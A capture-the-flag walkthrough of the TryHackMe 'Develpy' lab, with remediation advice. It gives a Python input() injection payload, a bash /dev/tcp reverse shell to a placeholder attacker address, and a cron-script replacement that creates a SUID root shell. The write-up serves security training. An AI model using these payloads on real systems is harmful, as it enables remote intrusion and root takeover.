# Develpy — TryHackMe Walkthrough

A walkthrough of the **Develpy** room on TryHackMe, covering network reconnaissance, enumeration of a custom web service running on port `10000`, exploitation of unsafe Python input handling to achieve remote code execution, and Linux privilege escalation through a root-owned cron job that executes a script in a user-writable directory. The walkthrough demonstrates command execution, reverse-shell access as `king`, user-flag retrieval, cronjob analysis, and abuse of the scheduled `root.sh` script to obtain root access.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, callback addresses, credentials, and recovered flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Develpy |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu; exact release not confirmed in the report) |
| Machine Type | Boot2Root |
| Primary Services | SSH, custom web application on TCP/10000 |
| Main Vulnerabilities | Unsafe Python input evaluation, root cronjob executing a script in a user-controlled directory |
| Initial Access | Python input injection → reverse shell as `king` |
| Privilege Escalation | Abusing root cron execution of `/home/king/root.sh` |
| Final Access | Root |

## Scope

The assessment focuses on the exposed SSH and custom web service, with particular attention to the Python application listening on TCP port `10000`. The local attack surface includes unsafe handling of user-supplied Python input and a scheduled task that executes `/home/king/root.sh` as root. The documented chain is remote code execution, reverse-shell access, cronjob enumeration, and privilege escalation.

## Objectives

- Enumerate exposed ports and identify running services.
- Inspect the web application exposed on port `10000`.
- Identify unsafe Python input handling and validate remote command execution.
- Establish a reverse shell as the `king` user.
- Enumerate the compromised host and retrieve the user flag.
- Inspect system cron configuration and identify privileged scheduled tasks.
- Determine whether the scheduled `root.sh` script can be modified by the compromised user.
- Abuse the root cronjob to obtain a privileged shell.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `Netcat` · `Python` · `Linux Enumeration` · `Cron` · `Bash` · `Linux Privilege Escalation`

## Attack Path

```text
Network reconnaissance
        |
        v
Discover TCP/10000 web application
        |
        v
Identify unsafe Python input handling
        |
        v
Remote command execution
        |
        v
Reverse shell as king
        |
        v
Retrieve user.txt
        |
        v
Enumerate /etc/crontab
        |
        v
Identify root cronjob running /home/king/root.sh
        |
        v
Replace or modify the script in the writable location
        |
        v
Cron executes attacker-controlled command as root
        |
        v
Root shell and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Begin with an Nmap scan to identify open ports and the services exposed by the target. The report identifies SSH and a custom web application running on TCP port `10000`.

**Nmap command:**

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![Develpy evidence 01](assets/develpy-step-01.png)

### 2. Enumerate the Web Application on Port 10000

Open the custom web service in a browser and inspect its functionality. The application prompts the user to enter a number of exploits to send. The error output shown in the report exposes a Python traceback and indicates that the application processes user-controlled input using Python's `input()`.

**Open the application:**

```text
http://<TARGET_IP>:10000/
```

![Develpy evidence 02](assets/develpy-step-02.png)

### 3. Initial Access — Python Input Injection

The report identifies unsafe handling of the supplied input. In Python versions where `input()` evaluates the entered expression (Python 2 behavior), untrusted input can be interpreted as Python code rather than treated as plain text. This can lead to remote code execution.

First, validate command execution with a harmless identity command:

```python
__import__("os").system("id")
```

The output in the report confirms command execution and identifies the application process context.

![Develpy evidence 03](assets/develpy-step-03.png)

### 4. Establish a Reverse Shell

After confirming remote command execution, use the Python expression to launch a Bash reverse shell. Replace the callback address with the IP address of your attacking machine's reachable TryHackMe VPN interface.

**Reverse-shell expression:**

```python
__import__("os").system("bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/1234 0>&1'")
```

Start a Netcat listener on the attacking machine using the same port:

```bash
nc -nvlp 1234
```

![Develpy evidence 04](assets/develpy-step-04.png)

Submit the reverse-shell expression to the web application:

![Develpy evidence 05](assets/develpy-step-05.png)

When the application processes the input, the listener should receive a connection. Verify the current user:

```bash
whoami
```

The report shows the shell running as `king`.

![Develpy evidence 06](assets/develpy-step-06.png)

### 5. Retrieve the User Flag

Enumerate the current working directory and inspect the files available to the `king` account. The report identifies `user.txt` in the user's working directory.

```bash
ls -la
cat user.txt
```

![Develpy evidence 07](assets/develpy-step-07.png)

### 6. Enumerate Scheduled Tasks

Inspect the system-wide cron configuration to identify jobs executed with elevated privileges.

```bash
cat /etc/crontab
```

The report shows a cron entry that runs `/home/king/root.sh` as `root`. The scheduled command runs once per minute. Because the script is located inside the `king` user's home directory, its ownership and write permissions must be checked carefully.

![Develpy evidence 08](assets/develpy-step-08.png)

### 7. Abuse the Root Cronjob

The report indicates that `king` cannot modify the existing root-owned `root.sh` file directly. It removes the file from the user-controlled directory and creates a replacement script at the same path. This is possible because the containing directory is writable by `king`.

**Remove the existing script:**

```bash
rm /home/king/root.sh
```

![Develpy evidence 09](assets/develpy-step-09.png)

Create a replacement script that copies Bash to `/tmp/bash` and sets the SUID permission bit:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/king/root.sh
```

Confirm the script contents:

```bash
cat /home/king/root.sh
```

![Develpy evidence 10](assets/develpy-step-10.png)

### 8. Obtain Root Access

Wait for the scheduled cronjob to execute the replacement script. Then check whether `/tmp/bash` has been created with the SUID bit set.

```bash
ls -l /tmp/bash
```

Execute the copied Bash binary with privileged mode enabled:

```bash
/tmp/bash -p
```

Verify the effective identity:

```bash
whoami
```

The report demonstrates that this results in a root shell.

![Develpy evidence 11](assets/develpy-step-11.png)

### 9. Retrieve the Root Flag

Once root access is confirmed, read the root flag:

```bash
cat /root/root.txt
```

![Develpy evidence 12](assets/develpy-step-12.png)

![Develpy evidence 13](assets/develpy-step-13.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Unsafe evaluation of user-supplied Python input | Critical | Allows remote command execution through the exposed application |
| Root cronjob executes a script from a user-writable directory | Critical | Allows a low-privileged user to influence commands executed as root |
| SUID Bash created in `/tmp` | High | Provides a privileged shell when the SUID binary is executed with `-p` |

## Remediation Recommendations

- Treat all application input as untrusted data. Never evaluate user-controlled input as Python code.
- Replace unsafe evaluation with strict input parsing and validation, such as accepting only an expected integer value.
- Run the web application under a dedicated, unprivileged service account.
- Ensure root cronjobs execute only scripts stored in root-owned directories that are not writable by unprivileged users.
- Verify ownership and permissions of every directory in a privileged script's path, not only the script itself.
- Use absolute paths and a controlled environment in scheduled scripts.
- Avoid creating SUID binaries in world-writable directories such as `/tmp`.
- Monitor scheduled task execution and changes to scripts referenced by root cronjobs.

## References

- [TryHackMe — Develpy](https://tryhackme.com/room/Develpy)
- [Python Documentation — Input](https://docs.python.org/3/library/functions.html#input)
- [GTFOBins](https://gtfobins.github.io/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)

---

*All screenshots are embedded directly in this README using standard Markdown image syntax. The 13 evidence images are stored in `assets/` and follow their order in the original DOCX. Commands are provided as copyable code blocks where the report supports an accurate transcription.*
